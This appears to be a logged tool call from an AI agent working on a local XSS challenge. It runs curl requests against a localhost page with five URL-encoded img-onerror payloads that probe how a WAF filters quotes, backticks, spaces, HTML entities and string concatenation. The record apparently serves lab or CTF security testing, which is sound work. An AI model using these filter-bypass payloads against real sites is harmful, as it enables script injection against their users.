# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试WAF对双引号/反引号/空格的过滤边界及Checker响应","directly_call_identifier":"test_waf_quote_boundary","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"echo \"=== Test 1: Double Quotes alert(\\\"XSS\\\") ===\"\ncurl -s -i \"http://127.0.0.1:32865/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%22XSS%22)%3E\" | grep -E \"HTTP/|solution-text|value=\"\necho -e \"\\n=== Test 2: Backticks alert(\\`XSS\\`) ===\"\ncurl -s -i \"http://127.0.0.1:32865/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%60XSS%60)%3E\" | grep -E \"HTTP/|solution-text|value=\"\necho -e \"\\n=== Test 3: Spaces alert( 'XSS' ) ===\"\ncurl -s -i \"http://127.0.0.1:32865/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%20%27XSS%27%20)%3E\" | grep -E \"HTTP/|solution-text|value=\"\necho -e \"\\n=== Test 4: HTML Entities inside single quotes alert('\u0026#88;\u0026#83;\u0026#83;') ===\"\ncurl -s -i \"http://127.0.0.1:32865/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22alert('%26%2388%3B%26%2383%3B%26%2383%3B')%22%3E\" | grep -E \"HTTP/|solution-text|value=\"\necho -e \"\\n=== Test 5: src=1 onerror ===\"\ncurl -s -i \"http://127.0.0.1:32865/page?name=%22%3E%3Cimg%20src%3D1%20onerror%3Dalert('X'%2B'SS')%3E\" | grep -E \"HTTP/|solution-text|value=\"","timeout":15}}
```

